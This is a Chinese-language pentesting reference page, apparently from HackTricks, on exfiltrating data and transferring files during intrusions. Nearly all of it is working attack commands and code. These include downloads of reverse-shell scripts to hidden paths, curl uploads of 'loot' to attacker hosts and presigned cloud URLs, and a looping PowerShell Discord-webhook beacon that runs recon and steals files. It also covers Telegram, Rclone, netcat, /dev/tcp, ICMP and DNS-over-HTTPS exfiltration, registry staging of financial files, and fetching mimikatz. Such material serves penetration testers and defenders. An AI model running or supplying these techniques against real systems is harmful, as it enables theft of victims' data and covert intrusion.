# <span class="translation-source-anchor" id="exfiltration"></span>数据外传

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> 如需端到端示例，了解如何将战利品暂存到 `C:\Users\Public`，并使用 Rclone 将其外传以伪装成合法备份，请查看以下工作流程。

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>常被列入白名单、可用于外传信息的域名

查看 [https://lots-project.com/](https://lots-project.com/)，了解可被滥用的常见白名单域名

## <span class="translation-source-anchor" id="copypaste-base64"></span>复制\&粘贴 Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>上传文件

- [**支持文件上传的简单 HTTP 服务器**](https://gist.github.com/UniIsland/3346170)
- [**打印 GET 和 POST 请求（包括标头）的简单 HTTP 服务器**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python 模块 [uploadserver](https://pypi.org/project/uploadserver/)：

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS 服务器**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

如果出口控制针对经典的 **TCP/443** 检查进行了调整，却对 **UDP/443** 管控宽松，强制使用 **HTTP/3** 就能让传输改走 **QUIC**，而不是基于 TCP 的 TLS。攻击者端点需要原生支持 HTTP/3（例如，已通过 `Alt-Svc: h3` 声明支持 HTTP/3 的反向代理或上传端点）。

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

一篇 2025 年的研究论文（QUIC-Exfil）发现，与基于 TLS 或 DNS 的通道相比，QUIC 的加密标头和动态地址变更会使防火墙层面的数据外传检测更加困难， 并展示了一种服务器首选地址方法，可将数据外传伪装成服务器端连接迁移。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>预签名 / 委托式对象存储上传

如果能够生成或获取短期有效的**签名 URL**，受害主机只需使用普通 HTTPS 客户端即可。这样无需在主机上安装云 SDK 或配置长期有效的凭据。<sup>[[8]](#references)</sup>这也有助于将流量混入常见的对象存储流量中。

**Linux / macOS（AWS S3 预签名 `PUT`）**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell（AWS S3 预签名 `PUT`）**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob 共享访问签名 URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- 预签名 URL / SAS 令牌通常会限定**路径**、**HTTP 方法**和**有效期**。<sup>[[8]](#references)[[10]](#references)</sup>
- 对于 Azure Blob 的 `Put Blob`，`x-ms-blob-type: BlockBlob` 是必需的。<sup>[[10]](#references)</sup>
- 此模式适用于 `curl`、`Invoke-WebRequest`，或任何能够发出原始 HTTPS `PUT` 请求的自定义植入程序。

### goshs

[goshs](https://github.com/patrickhener/goshs) 是 `python3 -m http.server` 的单二进制替代工具。<sup>[[4]](#references)</sup>
它支持上传、下载、WebDAV、SFTP、SMB、TLS、身份验证、共享链接以及带外协作功能（DNS、SMTP、NTLM 哈希捕获）。<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>用于 C2 和数据窃取的 Webhook（Discord/Slack/Teams）

Webhook 是只写的 HTTPS 端点，可接收 JSON 和可选的文件部分。它们通常被允许访问可信的 SaaS 域名，且无需 OAuth/API 密钥，因此适用于低门槛的信标通信和数据窃取。<sup>[[5]](#references)[[6]](#references)</sup>

要点：
- 端点：Discord 使用 https://discord.com/api/webhooks/<id>/<token>
- 发送 multipart/form-data POST 请求，其中包含名为 payload_json 的部分，其内容为 {"content":"..."}，并可选包含名为 file 的文件部分。
- 操作循环模式：定期信标通信 -> 目录侦察 -> 定向文件窃取 -> 转储侦察结果 -> 休眠。HTTP 204 NoContent/200 OK 表示已成功传送。

PowerShell 概念验证（Discord）：

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- 其他协作平台（Slack/Teams）也可采用类似模式，使用其传入 Webhook；相应调整 URL 和 JSON 架构即可。
- 有关 Discord Desktop 缓存工件的 DFIR 以及 Webhook/API 恢复，请参阅下方相关页面。<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Telegram Bot API 文件上传

可将分阶段收集的文件归档，并通过 HTTPS 使用 Telegram Bot API 的 `sendDocument` 方法发送到 Telegram 聊天。所引述的案例使用此通道窃取归档文件。<sup>[[16]](#references)[[17]](#references)</sup>

发送方需要有效的机器人令牌，以及一个机器人可以发消息的目标聊天。将聊天指定为 `chat_id`，并将本地归档文件作为 multipart/form-data 的 `document` 字段。托管 API 目前将文档大小限制为 50 MB；检查 JSON 的 `ok` 字段，以区分成功响应和 API 错误。<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>将注册表工件用作回传通道

如果代码已在构建或文档工作进程中执行，并且能够向软件包注册表进行身份验证，那么注册表本身就可以用作回传通道。在 GemStuffer 示例中，一个载荷使用获取的响应文件构建了**新 gem**，并尝试通过 RubyGems 的 `/api/v1/gems` 推送它；另一个载荷将获取的响应写入 `README.md`，移除了其 `.yardopts` 加载器， 并尝试发布**同一 gem 的新版本**。这与安装时钩子不同，并且需要有效的发布凭据和出站注册表访问权限。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

另一种变体将注册表的 **Webhook 配置用作存储**，而不是用作出站回调。它使用 zlib 压缩响应，以 URL 安全的 Base64 编码，移除填充字符，然后将其拆分为编号的 URL 片段，每段最多 220 个字符。使用有权管理 Webhook 的密钥时，`POST /api/v1/web_hooks` 接受 `gem_name` 和 `url`；`GET /api/v1/web_hooks.json` 会列出该账户保存的 URL。编号片段加上结束标记，使获授权的读取者能够重建数据。示例中的 `example.com` 主机只是保存值中的占位符，并不能证明存在可用的 C2 端点或成功交付。<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

对于最初的 [YARD `.yardopts` 执行路径](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds)，注册表通道只是执行后的潜在途径。必须单独确认成功的 `POST` 或之后可读取的产物；所引用的样本主要显示的是尝试发布和注册。<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>用于暂存和回传的 Windows 注册表值

在 Windows 主机上实现代码执行并有权限写入 HKLM 键的情况下，可以将文件内容暂存到 `REG_SZ` 值中，而不是存入单独的文件。据报告所述的工作流程，PowerShell 按扩展名和大小筛选最多 40 个文件，将其进行 Base64 编码，并将每个文件的原始路径和编码内容存入 `HKLM:\SOFTWARE` 下的编号值中。它还写入了一个计数值。这属于**本地暂存**，并非由注册表本身执行的数据外传；报告提到的是通过 SMB 单独复制以及通过 HTTP 上传。<sup>[[15]](#references)</sup>

同一份报告还描述了一次不同的备用凭据尝试：该操作通过 DCOM/CIM 执行，并使用远程注册表从 `HKLM\SOFTWARE\VC31` 返回结果。其结果未知。下面的简略示例展示的是财务文件暂存模式，而非之前的回传路径。<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

值名称可以任意指定。在这种模式下，计数器会在编码后大小检查**之前**递增。据报告所述，该脚本还会抑制写入错误。因此，`FINCOUNT` 记录的是经过处理的文件数，不一定是成功写入的值数；请检查哪些值实际存在。<sup>[[15]](#references)</sup> 对于另一种回传路径， 请参阅 [Impacket WMI 输出检索](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval)。

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone（云端/对象存储数据外传）

如今，操作者通常会**先在本地暂存窃取的数据**，然后使用 [Rclone](https://rclone.org/)，让传输看起来像普通的备份或同步任务。一个实用模式如下：

1. 一个常规远程端（`s3`、`webdav`、`drive`、`mega` 等）
2. 一个 `crypt` 包装器，使**内容和文件名在客户端加密**
3. 如果提供商对对象大小设有限制，或你希望使用更小的上传单元，可选用 `chunker` 包装器

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` 可以同时加密文件内容和名称。<sup>[[3]](#references)</sup>
- `chunker` 会透明地拆分大文件，并在下载时将其重新组装。<sup>[[11]](#references)</sup>
- `rclone.conf` 会以**混淆**形式存储 `crypt` 密钥，而非提供强有力的静态数据保护。<sup>[[3]](#references)</sup> 对于短期操作，最好使用专用的临时配置，并在之后将其删除。如果必须将其保留更长时间，优先使用加密配置处理（`RCLONE_CONFIG_PASS` / `--password-command`），而不是将未加密的 `rclone.conf` 留在磁盘上。<sup>[[11]](#references)</sup>
- 如果目标端已同步 **OneDrive**、**Google Drive** 或 **Dropbox**，将数据复制到同步目录中，就能借助已获准的客户端，而不必投放新的传输二进制文件。

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP 服务器（Python）

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP 服务器（NodeJS）

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP 服务器（pure-ftp）

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** 客户端

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali 作为服务器

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

或者**使用 samba**创建 SMB 共享：

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) 是一种单二进制文件替代方案，可通过 SMB 提供文件服务，并捕获连接客户端的 NTLM 哈希值。<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

攻击者必须运行 SSHd。

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

如果受害者启用了 SSH，攻击者就可以将受害者上的目录挂载到攻击者一端。

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>从受害者处下载文件

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>向受害者上传文件

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

感谢 **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>基于 HTTPS 的 DNS（DoH）

如果传统 UDP/53 DNS 流量过于显眼或遭到阻止，但出站 HTTPS 普遍允许通过，通常的 DNS 标签数据外传模式可以封装在发往公共解析器的 **DoH** 请求中。每个标签都应远低于 63 字节的 DNS 限制，并使用 Base32 等适用于 DNS 的字符集。

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

在 `exf.attacker.tld` 的权威 DNS 服务器上，按数字前缀对查询进行排序，并重建 Base32 数据流。这样，传输会经由 HTTPS 到达解析器，而不是使用传统的 UDP/53 DNS。<sup>[[2]](#references)</sup>

如需完整的双向 DNS 隧道工具（`iodine`、`dnscat2` 等），请查看[隧道页面](tunneling-and-port-forwarding.md)。

## **SMTP**

如果你能向 SMTP 服务器发送数据，就可以用 Python 创建一个 SMTP 服务器来接收数据：

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) 可以快速启动 SMTP 服务器，在带外（OOB）数据外泄场景中接收邮件回调。<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

收到的邮件和回调会直接显示在终端输出中。
可与 DNS 回调服务器结合，实现全面的 OOB 覆盖：

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

在 XP 和 2003 中默认可用（在其他系统中，需要在安装时显式添加）

在 Kali 中，**启动 TFTP 服务器**：

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**使用 Python 编写的 TFTP 服务器：**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

在**受害者**机器上，连接到 Kali 服务器：

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

使用一行 PHP 代码下载文件：

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**受害者**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

`debug.exe` 程序不仅可以检查二进制文件，还具备**从十六进制数据重建二进制文件的能力**。这意味着，只要提供二进制文件的十六进制数据，`debug.exe` 就能生成该二进制文件。不过请注意，debug.exe **只能组装大小不超过 64 KB 的文件**。<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

然后将文本复制粘贴到 Windows shell 中，就会创建一个名为 nc.exe 的文件。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [将文件传输到 Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google 公共 DNS - DNS over HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` 后端](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord 作为 C2 以及留下的缓存证据](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – 执行 Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord 取证套件（缓存解析器）](https://github.com/jwdfir/discord_cache_parser)
- [8] [使用预签名 URL 上传对象 - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil：利用 QUIC 的服务器首选地址功能实施数据窃取攻击](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob（REST API）- Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone 文档](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – RubyGems 和 RubyDoc 调查](https://www.rubyhack.ai/)
- [13] [JFrog 安全研究 – GemStuffer 分析](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gem 和 webhook 方法](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM 袭击欧洲学校](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag：边境上的兽人（白皮书）](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research - Gorbag：边境上的兽人从乌克兰收集情报](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Telegram 机器人 API - sendDocument](https://core.telegram.org/bots/api#senddocument)
